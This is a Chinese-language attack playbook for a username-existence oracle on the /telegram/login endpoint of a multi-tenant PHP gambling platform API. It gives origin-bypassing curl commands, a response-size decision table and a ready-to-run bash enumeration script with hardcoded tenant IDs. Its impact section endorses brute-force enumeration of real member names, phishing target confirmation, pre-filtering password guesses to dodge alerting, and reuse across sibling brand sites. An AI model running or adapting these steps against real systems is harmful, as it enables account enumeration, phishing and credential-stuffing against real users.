# PHP module 路由网关 /telegram/login 用户名存在性 oracle（110B / 123B 二分）

## 适用面

自研 PHP 多租户博彩平台 API 网关：

- 入口：`POST https://<API_HOST>/api/v1/index.php`，`Content-Type: application/x-www-form-urlencoded`
- 路由：`module=<模块>/<动作>`，仅 1 个 `module` 参数决定处理分支
- 响应统一信封：`{"status":"SUCCESS|ERROR","data":{...},"timestamp":"...","runTime":N}`
- 多租户：`merchantId` 参数即租户选择键，同一份代码按租户分库

`/telegram/login` 处理器在真正校验 Telegram 身份**之前**先查 `(merchantId, username)`，
并按查询结果分两档返回不同文案，从而形成 oracle。

## 前置条件

- 零账号 / 零 Cookie / 零 token / 零验证码
- `curl --noproxy '*'` 直连源站。走 CDN、平台 mitm 代理或企业代理会改写响应体/压缩方式，**字节分档直接错乱**，这是本打法第一大假阴性来源
- `--resolve <API_HOST>:443:<ORIGIN_IP>` + `-H 'Host: <API_HOST>'`，保证 SNI 与 Host 一致（裸机 Caddy 反代按 Host 分租户）
- 必须使用该租户**自己的 API Host**：module 路由在多租户同后端上按 Host 分租户，用主站前端域打 `/api/v1/*` 常被 SPA 兜底成 200/HTML（假阴性）
- 串行，单发间隔 ≥2.2s；本端点实测无效验证码、无限速、无封禁，但仍勿压测

## 判据表

| 请求 | 响应 | 含义 |
|---|---|---|
| `module=/zzqxNope/zzqxNope` | 200 / 108B `Invalid Action!` | 通道畅通、module 装载正常（基线，**必须**先过） |
| `/telegram/login` + 随机 username | 200 / 110B `Invalid Username!` | 该租户**无**此 username（阴性对照） |
| `/telegram/login` + 已存在 username | 200 / 123B `Invalid Telegram Registration!` | 该租户**有**此 username，但未绑定 Telegram（阳性） |
| 同一 username 换其他 merchantId | 200 / 110B | 该账号不属于该租户（oracle 含租户维度） |
| 阳性请求附加 TG 身份字段 | 仍 123B | handler 不消费 `id/auth_date/hash/telegramId`，判定只看 (merchantId, username) |

## 0. 通道基线（先证明打到真网关）

```bash
curl -sk --noproxy '*' --resolve "$H:443:$IP" -X POST "https://$H/api/v1/index.php" \
  -H "Host: $H" -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/zzqxNope/zzqxNope&merchantId=$MID" \
  -w '\n[%{http_code} %{size_download}]\n'
```

期望：`200 / 108B`

```json
{"status":"ERROR","data":{"message":"Invalid Action!"},"timestamp":"...","runTime":15}
```

不是 108B ⇒ 网关/路由/Host 有问题，**后续所有分档作废**，不要继续判读。

## 1. 阴性对照：随机 username

```bash
curl -sk --noproxy '*' --resolve "$H:443:$IP" -X POST "https://$H/api/v1/index.php" \
  -H "Host: $H" -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/telegram/login&merchantId=$MID&username=zzqxNOPE1794497685" \
  -w '\n[%{http_code} %{size_download}]\n'
```

期望：`200 / 110B`

```json
{"status":"ERROR","data":{"message":"Invalid Username!"},"runTime":20}
```

## 2. 阳性：已存在的 username

```bash
curl -sk --noproxy '*' --resolve "$H:443:$IP" -X POST "https://$H/api/v1/index.php" \
  -H "Host: $H" -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/telegram/login&merchantId=$MID&username=$KNOWN_USER" \
  -w '\n[%{http_code} %{size_download}]\n'
```

期望：`200 / 123B`

```json
{"status":"ERROR","data":{"message":"Invalid Telegram Registration!"},"runTime":18}
```

阳性账号必须来自**自有自建账号**（本任务用邮箱注册链零成本自建），
其存在性可用 `/users/syncData` 等模块独立确证，不依赖本 oracle 自身。

## 3. 跨租户归属判定

同一 `username` 换 2~3 个其他 `merchantId` 各发一次：

```bash
for M in $MID2 $MID3 $MID4; do
  curl -sk --noproxy '*' --resolve "$H:443:$IP" -X POST "https://$H/api/v1/index.php" \
    -H "Host: $H" -H 'Content-Type: application/x-www-form-urlencoded' \
    --data "module=/telegram/login&merchantId=$M&username=$KNOWN_USER" \
    -w ' [%{http_code} %{size_download}]\n'; sleep 2.2
done
```

期望：全部 `200 / 110B`。若某租户回 123B ⇒ 该 username 在该租户也存在（同名账号跨租户碰撞）。

## 4. 字段扰动（排除「只对 Telegram 身份生效」）

```bash
curl -sk --noproxy '*' --resolve "$H:443:$IP" -X POST "https://$H/api/v1/index.php" \
  -H "Host: $H" -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/telegram/login&merchantId=$MID&username=$KNOWN_USER&id=443093486&auth_date=1763000000&hash=$(openssl rand -hex 32)&telegramId=443093486&telegramUsername=zzqxqa1" \
  -w '\n[%{http_code} %{size_download}]\n'
```

期望：仍 `200 / 123B`。档位不因伪造 TG 字段而改变，说明之前的分档纯粹来自
`(merchantId, username)` 查表，与 Telegram 签名无关。

## 一键脚本

```bash
#!/usr/bin/env bash
# usage: bash telegram_login_username_oracle.sh https://<API_HOST> <ORIGIN_IP> <merchantId> <known_username>
set -u
H=${1#*://}; H=${H%%/*}; IP=${2#*://}; IP=${IP%%/*}; MID=$3; KUSER=$4
C=(curl -sk --noproxy '*' --resolve "$H:443:$IP" -H "Host: $H" -H 'Content-Type: application/x-www-form-urlencoded')
post(){ "${C[@]}" -X POST "https://$H/api/v1/index.php" -d "$1" -w ' | %{http_code} %{size_download}B'; echo; sleep 2.2; }
echo "[0] baseline";  post "module=/zzqxNope/zzqxNope&merchantId=$MID"
echo "[1] negative";  post "module=/telegram/login&merchantId=$MID&username=zzqxNOPE$RANDOM$RANDOM"
echo "[2] positive";  post "module=/telegram/login&merchantId=$MID&username=$KUSER"
echo "[3] cross-tenant (expect all 110B)"
for M in 1110 10266 50395 50307; do post "module=/telegram/login&merchantId=$M&username=$KUSER"; done
echo "[4] tg-fields tamper (expect still 123B)"
post "module=/telegram/login&merchantId=$MID&username=$KUSER&id=1&auth_date=1763000000&hash=$(openssl rand -hex 32)&telegramId=1&telegramUsername=zzqx"
```

## 失败时的常见原因（按概率排序）

1. **走了代理 / CDN 边缘** —— 响应被改写或压缩，字节数对不上；症状是 110/123 都不出现，或全变成某个固定大体积 HTML。修：`--noproxy '*'` + `--resolve` 钉源站
2. **Host 与 merchantId 不匹配** —— 一律回 110B，被误读成「账号不存在」。修：先跑 [0] 基线，再确认 Host 是**该 merchantId 的 API Host** 而不是主站前端域
3. **漏了 `Host:` 头** —— 裸机 Caddy 无默认站点时回 404/空，或落到别的租户
4. **该租户关闭了 Telegram 登录功能** —— 整个 module 不可用时回 108B `Invalid Action!`，此时 oracle 在该租户上不可用，换租户再试
5. **把 `username=` 空值当成阴性对照** —— 空值同样回 110B，与「不存在」不可区分；阴性对照必须用**随机串**
6. **并发送压** —— 本端点虽未观测到限速，但同类发码端点会触发风控；保持 ≥2.2s 串行

## 影响与边界

**能做的**

- 对任意 `merchantId` 批量判定某 username 是否属于该租户（单发 ~500ms，runTime 18~26ms，11 发串行无一被拦）
- 本族 username 由系统生成为 `A<9位数字>`，空间小，可低成本穷举枚举某租户的真实会员名
- 定向确认钓鱼 / 凭据复用验证目标是否存在
- 配合同网关已知的 `/users/login`（mobile+password 键）做「先判存在、再验口令」，把无效尝试从请求量与告警面里剔除

**没越界的部分（写清楚，避免复用者误判）**

- 本 oracle **只泄露存在性**，不回显昵称、余额、注册时间、手机号等任何字段
- 已验证时只使用自建测试账号，未枚举真实用户；判定逻辑可用任意字符串复现
- 不构成越权读写，不能单独用于登录或改密，属低危信息面，但可显著降低后续口令验证的噪声与成本

## 同族复用

同一 module 路由结构在其他租户的 API Host 上同样可用（本族为同后端站群，多个品牌域共用一套代码）。
移植时只需换 `API_HOST / ORIGIN_IP / merchantId`，判据（108B / 110B / 123B）保持不变；
若字节数整体偏移但**三档相对差异**仍在，仍按相对差分判读，不要死记绝对字节。